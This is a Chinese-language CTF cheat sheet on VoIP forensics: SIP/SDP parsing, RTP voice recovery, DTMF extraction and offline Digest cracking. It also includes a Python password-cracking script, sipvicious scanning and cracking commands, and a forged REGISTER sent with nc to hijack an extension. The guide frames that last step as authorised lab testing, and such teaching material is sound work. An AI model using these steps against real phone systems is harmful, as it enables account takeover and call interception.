---
title: CTF Misc - VoIP/电话取证与攻击：SIP/RTP 全链路
categories: ["misc"]
topics:
  - SIP 报文、事务与对话标识
  - SDP 协商与 RTP payload type
  - Digest 认证与口令爆破
  - RTP 流还原语音
  - DTMF 按键提取（RFC 4733）
signals:
  - sip
  - rtp
  - voip
  - sdp
  - invite
  - dtmf
  - tshark
  - digest
load_when: 题目给 pcap 且含 5060 端口、SIP 报文或 RTP 流，要听语音、读按键或破解 SIP 口令。
---

# CTF Misc - VoIP/电话取证与攻击：SIP/RTP 全链路

> **适用版本**: tshark 4.x/5.0，Wireshark 4.x，sox 14.4+，ffmpeg 6/7，sipvicious 0.3.x，Python 3.10+
> **最后更新**: 2026-12-04
> **覆盖**: SIP 请求/响应与对话标识、SDP 协商、Digest 认证计算、RTP 头与语音还原、RFC 4733 DTMF 提取、注册劫持与呼叫注入
> **参考**: RFC 3261、RFC 3550、RFC 4733、tshark man page、sipvicious、Digest 认证

---

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)（SIP 报文 / SDP 与 PT / Digest 认证 / RTP 还原 / DTMF）
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

判断手里是「信令」还是「媒体」：SIP 走 5060（TLS 5061），RTP 走偶数高位端口。关键是先读出 SDP，否则拿到 RTP 也不知用什么编码解。

第一信号：

- 明文文本以 `INVITE sip:` / `REGISTER sip:` / `SIP/2.0 200 OK` 开头 —— SIP 信令。
- UDP 报文以 `0x80` 开头且长度 ≥12，第二个字节低 7 位是 PT（如 `0x00`/`0x08`/`0xE5`）—— RTP。
- 端口 5060/5061 —— SIP；端口 10000–20000 的偶数端口 —— 常见 RTP 动态端口。
- 报文体 `v=0` `m=audio` `a=rtpmap` —— SDP，紧跟在 INVITE/200 OK 之后。
- 大量同长度 UDP 小包（160–180 字节）单向流动 —— G.711 20ms 打包的语音。
- RTCP 包 PT=200–204 —— 只出现在控制端口（RTP 端口 +1）。

五分钟命令清单：

```bash
file capture.pcap; capinfos capture.pcap | head -20
tshark -r capture.pcap -q -z io,phs | head -30
tshark -r capture.pcap -Y sip -T fields -e frame.number -e sip.Method -e sip.Status-Code | head -20
tshark -r capture.pcap -Y rtp -T fields -e rtp.ssrc -e rtp.p_type -e ip.src -e udp.srcport | sort | uniq -c | head
tshark -r capture.pcap -q -z rtp,streams
tshark -r capture.pcap -q -z sip,tree 2>/dev/null | head -40
```

| 现象 | 推断 | 下一步 |
|---|---|---|
| `INVITE` 后跟 `401 Unauthorized` | 需要 Digest 认证 | 找 `Authorization` 或爆破 |
| `m=audio 4012 RTP/AVP 0` | PT=0 即 PCMU μ-law | 按 8kHz 单声道还原 |
| `a=rtpmap:101 telephone-event/8000` | 有 DTMF 事件流 | 提取 PT=101 载荷读 event |
| `m=audio ... RTP/AVP 8` | PCMA/A-law | sox 用 `-e a-law` |
| 只有 RTP 没有 SIP | 中途抓包或加密信令 | 按 PT 与包长猜编码 |
| `REGISTER` 的 Contact 指向可疑 IP | 注册劫持 | 追踪该 Contact 后的 INVITE |
| 二进制且 `0x80` 后长度异常 | SRTP | 找 `a=crypto` 或 SDES 密钥 |

## 核心知识点

### SIP 报文与对话标识

SIP 是文本协议，请求行 `方法 请求URI SIP/2.0`，响应行 `SIP/2.0 状态码 原因`。六个基本方法：`INVITE`、`ACK`、`BYE`、`CANCEL`、`REGISTER`、`OPTIONS`。典型状态码：`100 Trying`、`180 Ringing`、`183 Session Progress`、`200 OK`、`401 Unauthorized`、`407 Proxy Authentication Required`、`486 Busy Here`、`487 Request Terminated`、`603 Decline`。

必须记住的头域：

| 头域 | 作用 | 取证价值 |
|---|---|---|
| `Via` | 记录走过的 hop，含 `branch=z9hG4bK…` | 定位代理与拓扑 |
| `From` | 主叫，`tag=` 参与对话标识 | 判断谁打的 |
| `To` | 被叫，`200 OK` 里才加 `tag=` | 判断打给谁 |
| `Call-ID` | 全局唯一，同一次呼叫所有报文相同 | 归并一次会话 |
| `CSeq` | `序号 方法`，序号单调递增且方法须匹配 | 排序、发现重放/注入 |
| `Contact` | 可达地址 `sip:user@ip:port` | 注册劫持的落点 |
| `Max-Forwards` | 跳数上限，常见 70 | 判断伪造 |
| `Content-Type` | 一般为 `application/sdp` | 后接 SDP 体 |

对话标识（dialog ID）= `Call-ID` + 本地 `tag` + 远端 `tag` 三元组；只看 `Call-ID` 会把「同一呼叫的分支」和「多个并发呼叫」混在一起。`CSeq` 序号必须严格递增，出现倒退或重复意味着重放或注入。

### SDP 协商与 payload type

SDP 是 `key=value` 行文本，跟在 INVITE/200 OK 的头部空行之后：

```text
v=0
o=bob 2890844526 2890844526 IN IP4 10.0.0.5
s=-
c=IN IP4 10.0.0.5
t=0 0
m=audio 4012 RTP/AVP 0 8 101
a=rtpmap:101 telephone-event/8000
a=fmtp:101 0-15
```

`m=audio <端口> RTP/AVP <PT列表>` 给出媒体端口与候选 payload type。静态 PT 映射固定：`0`=PCMU（G.711 μ-law，8kHz）、`8`=PCMA（G.711 A-law）、`9`=G.722、`18`=G.729。动态 PT 必须靠 `a=rtpmap:<PT> <编码>/<时钟率>[/声道]` 解释，例如 `a=rtpmap:101 telephone-event/8000`。

RTP 头固定 12 字节，位布局：

| 位 | 字段 | 注意 |
|---|---|---|
| 0–1 | V=2 | 不是 2 就不是 RTP |
| 2 | P | 有填充，尾部字节数在最后 |
| 3 | X | 有扩展头，跳过 4+4n 字节 |
| 4–7 | CC | CSRC 个数，×4 字节 |
| 8 | M | 标记帧边界，语音里常表示静音后首包 |
| 9–15 | PT | 与 SDP 的 `m=` 列表对应 |
| 16–31 | seq | 每包 +1，用于排序与丢包统计 |
| 32–63 | timestamp | 采样点计数，8kHz 下 160 = 20ms |
| 64–95 | SSRC | 流标识，按它分流 |

`sox`/`ffmpeg` 只能吃有序的裸流，所以还原前必须按 `seq` 排序并按 `timestamp` 补静音。

### Digest 认证的计算方式

SIP 认证复用 HTTP Digest（RFC 3261 第 22.4 节）。服务器 401/407 返回挑战：

```text
WWW-Authenticate: Digest realm="biloxi.com", nonce="dcd98b71...", algorithm=MD5, qop="auth"
```

客户端回 `Authorization: Digest username="bob", realm="biloxi.com", nonce="…", uri="sip:biloxi.com", response="…", qop=auth, nc=00000001, cnonce="…"`。核心三条公式：

```text
HA1 = MD5(username ":" realm ":" password)
HA2 = MD5(method ":" uri)
response = MD5(HA1 ":" nonce ":" HA2)                          # 无 qop
response = MD5(HA1 ":" nonce ":" nc ":" cnonce ":" qop ":" HA2) # qop=auth
```

`407` 用 `Proxy-Authenticate`/`Proxy-Authorization`，realm 与 nonce 同样可得。爆破的可行性来自：realm/nonce/uri/method/nc/cnonce 全在包里，只要字典够就能离线算，不需要真发请求。注意 `uri` 必须逐字符与报文一致，末尾多余空格或大小写差异会让结果全错。

### RTP 头与语音还原

拿到 SDP 的端口与 PT 后，过滤出单向 RTP 流，按 seq 排序，拼出裸载荷再交给 sox：

```bash
# 只取一方的流（按源 IP 过滤），输出裸 μ-law
tshark -r c.pcap -Y "rtp && ip.src==10.0.0.5" -T fields -e rtp.seq -e rtp.payload \
 | sort -n | cut -f2 | tr -d ':' | xxd -r -p > call.raw
sox -t raw -r 8000 -e mu-law -c 1 call.raw call.wav
```

字段名以 `tshark -G fields | grep rtp` 为准，不同版本可能叫 `rtp.payload` 或 `rtp.data`。A-law 把 `-e mu-law` 换成 `-e a-law`；G.722 用 `-r 16000 -e s16le` 前先过一遍解码器（**需实测**）。丢包会在语音里造成爆音，`-z rtp,streams` 给出的 lost 百分比可先判断质量。

### DTMF 按键提取

按键不走音频，而是 RFC 4733 telephone-event 包（取代 RFC 2833），典型 PT 由 SDP 的 `a=rtpmap:101 telephone-event/8000` 声明。载荷 4 字节：

```text
 0                   1                   2                   3
|     event(8)    |E|R| volume(6) |         duration(16)        |
```

`event` 码 0–15 依次是 `0`–`9`、`*`、`#`、`A`、`B`、`C`、`D`；`E` 位标记事件结束，`M` 位（在 RTP 头的 marker 位）标记新事件开始；`duration` 以时间戳单位计。判据：只取 `E=1` 或每个事件的首包，否则同一按键会重复输出十几次。

```bash
tshark -r c.pcap -Y "rtp.p_type==101" -T fields -e rtp.seq -e rtp.payload | sort -n | cut -f2 \
 | python3 -c "import sys;m='0123456789*#ABCD'
for l in sys.stdin:
    b=bytes.fromhex(l.strip().replace(':',''))
    if len(b)>=4 and b[1]&0x80: print(m[b[0]],end='')"
```

若 SDP 未声明 telephone-event 而音频里能听到按键音，就得做双音多频检测（Goertzel 对 697/770/852/941 与 1209/1336/1477/1633 Hz 组合），可用 `sox in.wav -n spectrogram` 人工看，或写脚本判峰值（**需实测**）。

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范/协议层（RFC 3261 的 SIP 事务与对话标识、RFC 3550 的 RTP 头、RFC 4733 的 telephone-event 是否仍成立）｜L2 实现/解析层（tshark 4.x 的 `sip.*`/`rtp.*` 字段、`-z rtp,streams`、sox/ffmpeg 的编解码器、sipvicious 的可用性）｜L3 工具/环境层（TLS/SRTP 默认化、端口非常规化、容器缺编解码器、抓包点位置）｜L4 题型/出题层（CTF 以还原语音与提 DTMF 为主，真实环境已全面加密）；L1 稳定，L3 的加密默认化是这条路线最大的敌人。
- **L1｜SIP 对话标识三元组**：仍然成立。`Call-ID` 加本地 `tag` 加远端 `tag` 才是一次对话，只看 `Call-ID` 会把同一次呼叫的分支与并发呼叫混在一起；`CSeq` 的「序号+方法」必须严格递增且方法匹配，出现倒退或重复即重放/注入；这套语义在 RFC 3261 与其后的勘误里没有变化，本文「SIP 报文与对话标识」整节可直接用。
- **L1｜SDP 与静态 payload type**：仍然成立。`m=audio <端口> RTP/AVP <PT列表>` 里的 0=PCMU、8=PCMA、9=G.722、18=G.729 是 IANA 静态映射，多年未变；动态 PT 仍必须靠 `a=rtpmap:<PT> <编码>/<时钟率>` 解释，`a=rtpmap:101 telephone-event/8000` 就是按键流的标志。判据是 `m=` 里的 PT 与 `a=rtpmap` 是否对得上，对不上就只能靠包长与听感猜。
- **L1｜SIP Digest 的算法族收窄**：窗口收窄。RFC 3261 的 MD5 公式（HA1/HA2/response，含 `qop=auth` 时的 nc/cnonce 拼接）仍是最常见的题型；但 RFC 8760（2020-03）为 SIP 增加了 SHA-256 与 SHA-512-256，2023 年后部分设备开始出现 `algorithm=SHA-256`，此时按 MD5 算怎么都对不上，先读 401/407 里的 `algorithm=` 参数再选公式。
- **L1｜RTP 头的 12 字节与扩展位**：仍然成立。版本位必须是 2、`P` 位表示尾部填充、`X` 位表示有扩展头（要跳 4+4n 字节）、`CC` 决定 CSRC 个数、`seq` 用于排序、`timestamp` 在 8kHz 下 160 就是一个 20ms 包；这些定义自 RFC 3550 起未变，本文「RTP 头与语音还原」里「不跳扩展头会把音频错位成噪声」这条仍是高频坑。
- **L2｜tshark 4.x 的 rtp/sip 字段与统计**：条件可用。`sip.Method`、`sip.Status-Code`、`sip.Call-ID`、`rtp.ssrc`、`rtp.p_type`、`rtp.seq`、`rtp.timestamp` 在 4.6.x（2026）里仍在，`-z rtp,streams` 需要 `-q` 且依赖 RTP 解析器被启用；不同版本对 `rtp.payload` 与 `rtp.data` 的命名有分叉，写脚本前用 `tshark -G fields | grep -E '^F.*rtp\.'` 核对，别照抄旧博客。
- **L2｜sipvicious 与离线爆破**：窗口收窄。sipvicious 0.3.x 长期低维护，在 Python 3.12（2023-10）之后有依赖兼容问题（旧模块被移除），`svcrack` 可能起不来；纯离线爆破不依赖它——realm/nonce/uri/method/nc/cnonce 全在包里，用本文那段 20 行 Python 就能算，`uri` 必须逐字符与报文一致，末尾多一个空格结果就全错。
- **L2｜sox 与 ffmpeg 的编解码器覆盖**：条件可用。G.711（μ-law/A-law）sox 一直支持，`sox -t raw -r 8000 -e mu-law -c 1` 仍是标准写法；G.722 要按 16kHz 处理，G.729 需要 bcg729 之类的外部解码器，Opus 只能走 ffmpeg。2023 年后的镜像里 sox 常被裁掉非自由编解码器，先 `sox --i` 与 `ffmpeg -decoders` 探能力再选路径。
- **L3｜TLS/SRTP 的默认化**：已失效（针对现网抓包）。SIP over TLS 走 5061、媒体走 SRTP 已是 2023 年后设备的默认，纯 SRTP 且没有 `a=crypto` 的 SDES 内联密钥时，除了握手与包长侧信道什么都拿不到；CTF 题目为了可解通常仍给明文 5060 + 裸 RTP，一旦发现首字节不是合法 RTP 版本位、或 SIP 报文全是二进制，就要立刻转「只能做流量分析」的分支并在报告里写明。
- **L3｜非常规端口与抓包点**：条件可用。SIP 跑 5080/8080、RTP 跑 30000 以上并不罕见，靠端口识别会漏；正确做法是先 `tshark -q -z io,phs` 看协议分层，再用 `rtp` 显示过滤器而不是端口过滤。抓包点也很关键：在核心交换机镜像口抓往往只拿到单方向，导致 `tcap`/`Call-ID` 配对不成对，结论要标注不完整。
- **L4｜题型从「听语音」转向「读信令缺陷」**：仍然成立但重心变化。2019 年前后主流是「还原 wav 听出 flag」，2023 年后更多是「按 CSeq 不递增找注入」「按 REGISTER 的 Contact 变化判注册劫持」「从 SIP INFO 的 `application/dtmf-relay` 直接读按键」；真实世界同期在往 WebRTC 的 DTLS-SRTP 走，明文 SIP 只在内网与靶场里还存在，题目给 5060 明文本身就是最强的场景提示。
- **验证**：`tshark -G protocols | grep -Eic '^(sip|rtp)$'` 应非零；对样本跑 `tshark -r c.pcap -q -z rtp,streams` 应列出 SSRC 与包数，再 `soxi out.wav` 的时长应约等于包数 × 20ms（8kHz 单声道）；最后用抓包里一条合法 `Authorization` 反算 Digest，能复现出同样的 `response` 才说明公式与 `uri` 的取法都对。

## 攻击链与解题流程

### Step 1 摸清协议栈与流

```bash
capinfos c.pcap | head -12; tshark -r c.pcap -q -z io,phs; tshark -r c.pcap -q -z endpoints,ip | head -20
```

前提：pcap 可读。失败分支：`capinfos` 报未知链路类型，试 `editcap -F pcap` 转标准 pcap；分段抓包用 `mergecap -w all.pcap part*.pcap` 合并。

### Step 2 抽出全部 SIP 会话

```bash
tshark -r c.pcap -Y sip -T fields -e frame.number -e ip.src -e ip.dst \
  -e sip.Method -e sip.Status-Code -e sip.Call-ID -e sip.CSeq.method > sip.tsv
tshark -r c.pcap -Y "sip.Method==INVITE" -V | grep -E '^(From|To|Call-ID|Contact|m=|a=rtpmap)' 
```

前提：信令明文。失败分支：走 TLS 5061 时内容不可读，转 Step 5 从 RTP 侧猜编码。

### Step 3 还原语音

```bash
tshark -r c.pcap -Y "rtp && rtp.ssrc==0x1a2b3c4d" -T fields -e rtp.seq -e rtp.payload \
 | sort -n | cut -f2 | tr -d ':' | xxd -r -p > s.raw
sox -t raw -r 8000 -e mu-law -c 1 s.raw s.wav; ffmpeg -f mulaw -ar 8000 -ac 1 -i s.raw s2.wav
```

前提：知道 PT 与时钟率。失败分支：听不出人声就换 `a-law`/`s16le` 再试；噪声大时 `sox s.wav -n spectrogram -o spec.png` 看图判断。

### Step 4 提按键

```bash
tshark -r c.pcap -Y 'rtp.p_type==101' -T fields -e rtp.timestamp -e rtp.payload | head
tshark -r c.pcap -Y 'sip' -V | grep -i 'telephone-event'
```

前提：SDP 声明了 telephone-event。失败分支：没有该 PT 就回 Step 3 转音频做 DTMF 检测。

### Step 5 认证与爆破

```bash
tshark -r c.pcap -Y 'sip.Status-Code==401 or sip.Status-Code==407' -V | grep -iE 'WWW-Authenticate|Proxy-Authenticate'
python3 crack_sip.py -f dict.txt -u bob -r biloxi.com -n dcd98b71... -m INVITE -i sip:biloxi.com
sipvicious_svcrack -u bob --wordlist dict.txt --realm biloxi.com --nonce dcd98b71... udp://10.0.0.5:5060
```

前提：拿到 realm 与 nonce。失败分支：nonce 过期就重放 401 报文重新取；只在有 `qop=auth` 时需 nc/cnonce，别用错公式。

### Step 6 注册劫持与呼叫注入（授权测试）

```bash
sipvicious_svmap 10.0.0.0/24; sipvicious_svwar -e 100-999 udp://10.0.0.5   # 扫服务、枚举扩展号
# 伪造 REGISTER：Contact 改成攻击机，Expires 设大
printf 'REGISTER sip:10.0.0.5 SIP/2.0\r\nVia: SIP/2.0/UDP 10.0.0.9:5060;branch=z9hG4bK1\r\nFrom: <sip:100@10.0.0.5>;tag=a\r\nTo: <sip:100@10.0.0.5>\r\nCall-ID: x1@10.0.0.9\r\nCSeq: 1 REGISTER\r\nContact: <sip:100@10.0.0.9:5060>\r\nExpires: 3600\r\nContent-Length: 0\r\n\r\n' \
 | nc -u -w2 10.0.0.5 5060
```

前提：已在靶场环境且有授权。失败分支：被 403 拒绝说明服务端校验了 Contact 域；被 401 拒绝需先带 Authorization 完成挑战。

## 常见变体与绕过

- **信令 TLS/媒体 SRTP**：5061 上只看到握手，需从 `a=crypto` 或 SDES 拿密钥；纯 SRTP 且无密钥时只能做流量分析（时长、包率）。
- **非标准端口**：SIP 跑 5080/8080，RTP 跑 30000+，先用 `-z io,phs` 再猜。
- **G.729/G.722 编码**：sox 不直接支持，用 ffmpeg 或 `bcg729` 解码器（**需实测**）。
- **按键走 SIP INFO**：包里是 `Content-Type: application/dtmf-relay`，正文 `Signal=5`，不必解 RTP。
- **按键走 inband**：音频内双音，需 Goertzel 检测。
- **RTP 头扩展**：`X=1` 时不跳过扩展会把音频错位成噪声。
- **重传与重复 seq**：同一 seq 多份（NAT 重传）会让语音重复，去重保首包。
- **双向混流**：两方音频拼在一个 wav 里像吵架，务必按 `ip.src` 或 `rtp.ssrc` 分开导。
- **伪造 CSeq/From tag**：用于注入，检测靠 CSeq 不递增、tag 复用。

## 工具与脚本模板

```python
# 离线校验 SIP Digest：字典爆破 + 单次验证
import hashlib
def h(s): return hashlib.md5(s.encode()).hexdigest()

def resp(user, realm, pwd, method, uri, nonce, qop=None, nc=None, cnonce=None):
    ha1 = h(f"{user}:{realm}:{pwd}")
    ha2 = h(f"{method}:{uri}")
    if qop:
        return h(f"{ha1}:{nonce}:{nc}:{cnonce}:{qop}:{ha2}")
    return h(f"{ha1}:{nonce}:{ha2}")

def crack(wordlist, target, **kw):
    for pwd in open(wordlist, errors='ignore'):
        pwd = pwd.rstrip('\n')
        if resp(pwd=pwd, **kw) == target:
            return pwd
    return None
```

```bash
# 一键把某个 SSRC 的 RTP 还原为 wav（PT 与编码按 SDP 调整）
ssrc=0x1a2b3c4d; enc=mu-law; rate=8000
tshark -r c.pcap -Y "rtp && rtp.ssrc==$ssrc" -T fields -e rtp.seq -e rtp.payload \
 | sort -n | awk -F'\t' '{print $2}' | tr -d ':' | xxd -r -p > out.raw
sox -t raw -r $rate -e $enc -c 1 out.raw out.wav && soxi out.wav
# 文本型按键（SIP INFO）
tshark -r c.pcap -Y 'sip.Content-Type contains "dtmf"' -T fields -e text | grep -o 'Signal=[0-9*#]'
```

## 易错点与验证

| 现象 | 原因 | 处理 |
|---|---|---|
| 解出的 wav 全是噪声 | PT 与实际编码不符 | 依次试 mu-law/a-law/s16le |
| 语音断断续续 | 丢包或未按 seq 排序 | 先 `sort -n` 再合成 |
| 语音速度异常 | 时钟率错（8k vs 16k） | 按 `a=rtpmap` 的 rate 改 `-r` |
| 按键重复十几遍 | 同一事件多个 duration 包 | 只取 `E=1` 或首包 |
| Digest 算不对 | `uri`/`method` 与报文不一致 | 逐字符比对，注意大小写与空格 |
| 爆破全失败 | nonce 已过期或算法非 MD5 | 重取挑战；查 `algorithm=SHA-256` |
| 找不到 RTP | 端口被 SDP 之外的协议占用 | 按 `rtp` 显示过滤而非端口 |
| 双向语音混在一起 | 未按 SSRC/源 IP 分离 | 分两次导出再听 |
| `-z rtp,streams` 无输出 | tshark 未启用 RTP 解析或包被切片 | 加 `-2`、`-o rtp.heuristic_rtp:TRUE` |
| SRTP 解不开 | 缺 SDES 密钥或未协商 | 找 `a=crypto:1 AES_CM_128_HMAC_SHA1_80 inline:…` |

如何确认假设：`soxi` 输出的采样率/声道/时长应与 `seq` 包数 × 20ms 吻合；`tshark -z rtp,streams` 的 SSRC 与包数应与手工统计一致；Digest 结果可用抓包里的合法 `Authorization` 反算验证公式（用已知明文口令回归）。

## 进阶方向

- SIP 事务状态机（RFC 3261 第 17 节）视角的重放与乱序注入检测。
- ICE/TURN 场景下媒体绕行导致的抓包缺口与旁路还原。
- 从 RTCP SR/RR 的丢包与抖动报告反推网络路径与中间人位置；同 SSRC 混流的说话人分离。
- SRTP 密钥推导（SDES 内联密钥泄漏）与 DTLS-SRTP 指纹校验（**需实测**）。

## 参考来源

- [RFC 3261：SIP 协议与 Digest 认证（22.4 节）](https://www.rfc-editor.org/rfc/rfc3261.txt) — 访问于 2026-12-04
- [RFC 3550：RTP/RTCP 报文格式与 SSRC 语义](https://www.rfc-editor.org/rfc/rfc3550.txt) — 访问于 2026-12-04
- [RFC 4733：telephone-event 与 DTMF 载荷格式](https://www.rfc-editor.org/rfc/rfc4733.txt) — 访问于 2026-12-04
- [tshark man page（显示过滤、字段导出与 -z 统计）](https://www.wireshark.org/docs/man-pages/tshark.html) — 访问于 2026-12-04
- [SIPVicious：svmap/svwar/svcrack 用法](https://raw.githubusercontent.com/EnableSecurity/sipvicious/master/README.md) — 访问于 2026-12-04
- [Digest access authentication（含 SIP digest 一节）](https://en.wikipedia.org/wiki/Digest_access_authentication) — 访问于 2026-12-04